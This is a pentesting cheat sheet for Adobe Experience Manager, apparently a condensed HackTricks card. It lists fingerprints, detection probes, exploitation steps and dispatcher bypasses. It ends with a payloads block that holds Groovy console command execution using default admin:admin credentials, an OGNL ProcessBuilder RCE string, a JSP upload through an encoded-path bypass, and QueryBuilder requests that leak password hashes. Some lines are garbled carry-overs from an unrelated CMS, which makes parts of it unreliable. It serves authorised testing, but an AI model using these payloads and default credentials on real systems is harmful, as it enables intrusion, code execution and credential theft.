# AEM (Adobe Experience Manager) Pentesting

`network-services-pentesting/pentesting-web/aem-adobe-experience-cloud.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/aem-adobe-experience-cloud.md)

> Adobe Experience Manager (Sling/Felix/JCR CMS) commonly exposes dangerous dev endpoints, weak Dispatcher rules and default creds, giving unauth paths from info disclosure and QueryBuilder hash leaks up to Groovy/OGNL/JSP RCE.

## Fire when you see (fingerprints)
- Header X-Dispatcher (e.g. hu1) added by AEM Dispatcher
- Header X-Vary: Accept-Encoding with nosniff
- /etc.clientlibs/ static path returns JS/CSS
- /libs/granite/core/content/login.html with 'Adobe Experience Manager' banner
- </script><!--/* CQ */--> comment at bottom of HTML
- X-DNN... no — AEM markers: CRXDE Lite 'CRXDE Lite', Content Explorer response markers
- Cookies/paths referencing crx, sling, cq


## Detection
- curl -s -I https://target | egrep -i 'aem|sling|cq'
- Probe /system/console/status-*, /system/console/bundles (403 default)
- Probe /crx/de/index.jsp (marker 'CRXDE Lite'), /crx/explorer/browser/index.jsp ('Content Explorer'), /crx/repository/test (401 + 'webdav' in WWW-Authenticate)
- /bin/querybuilder.json?path=/ to leak page tree / users
- /API/PersonaBar/GetStatus returns dnnVersion... no — AEM version via APSB bulletins vs service pack
- Run aem-hacker enumeration; Tenable WAS plugin 115065 detects QueryBuilder hash disclosure & encoded-slash bypass


## Exploitation
- Anonymous POST servlet: POST /.json with :operation=import plants JCR nodes
- QueryBuilder user/hash disclosure: /bin/querybuilder.json?path=/home&type=rep:User&p.hits=full returns rep:password hashes under default ACLs
- Groovy Console RCE: curl -u admin:admin -d 'script=println "pwn".execute()' /bin/groovyconsole/post.json
- AEM Forms JEE devMode OGNL RCE (CVE-2025-54253) via /adminui/debug?expression=
- JSP upload RCE via dispatcher bypass + :operation=import writing /content/evil.jsp;%0aa.css
- SSRF->RCE historical <6.3 via /libs/mcm/salesforce/customer.html;%0aa.css?authorization_url=http://127.0.0.1:4502/...
- WCMDebugFilter reflected XSS ?debug=layout (CVE-2016-7882)
- OSGi bundle-upload RCE via /system/console/bundles if creds found (osgi-infect)
- CRXDE Lite/DavEx JCR read+write when /crx/server populated


## Escalation
- QueryBuilder hash disclosure -> crack rep:password -> authenticated admin -> Package Manager / Groovy / SQL console RCE
- Anonymous JCR import -> plant JSP -> request it -> code exec as AEM process user
- SSRF (DnnImageHandler analog / salesforce proxy) -> internal console reach -> RCE


## Bypasses
- Dispatcher semicolon + allowed extension: /bin/querybuilder.json;%0aa.css?path=/
- Encoded-slash bypass (KB ka-27832): GET /%2fbin%2fquerybuilder.json?path=/etc
- Encoded chars %2f/%3B reach /bin/querybuilder.json and /etc/truststore.json when path filters block
- Triple-slash form ///crx///de///index.jsp and suffixes ;%0a<rand>.css/.html/.ico and ?<rand>.css
- X-Forwarded-For style forwarding-header manipulation to bypass... (AEM Dispatcher auth checker bypass APSB25-90)


## Payloads
```
GET /bin/querybuilder.json;%0aa.css?path=/home&type=rep:User
GET /%2fbin%2fquerybuilder.json?path=/home&type=rep:User&p.hits=full&p.nodedepth=2
curl -u admin:admin -d 'script=println "pwn".execute()' https://target/bin/groovyconsole/post.json
curl -k "https://target:8443/adminui/debug?expression=%23cmd%3D%27whoami%27,%23p=new%20java.lang.ProcessBuilder(%23cmd).start()..."
POST /content/evil.jsp;%0aa.css with :operation=import and jcr:data=<% out.println("pwned"); %>
```


## Tools
- aem-hacker (aem_hacker.py -u https://target --host attacker-ip); aem_ssrf2rce.py
- Tenable WAS plugin 115065
- osgi-infect
- Burp Collaborator / Interactsh


## Notes
- Default creds admin:admin, author:author, replication:replication
- CVE-2025-54253/54254 (Forms JEE) unauth OGNL RCE + XXE file read
- APSB25-115 (CVE-2025-64537/64539) critical stored XSS Dec 2025; push to 6.5.24 / Cloud 2025.12
- Felix console default admin:admin only if Basic-auth config unchanged; confirm CSRF protection before treating console state-change as forgeable
- CRXDE Lite needs DavEx bundle; empty root + 404 on /crx/server/... means DavEx stopped


## Related
- .NET/Java deserialization gadgets
- Struts OGNL injection
- SSRF to cloud metadata
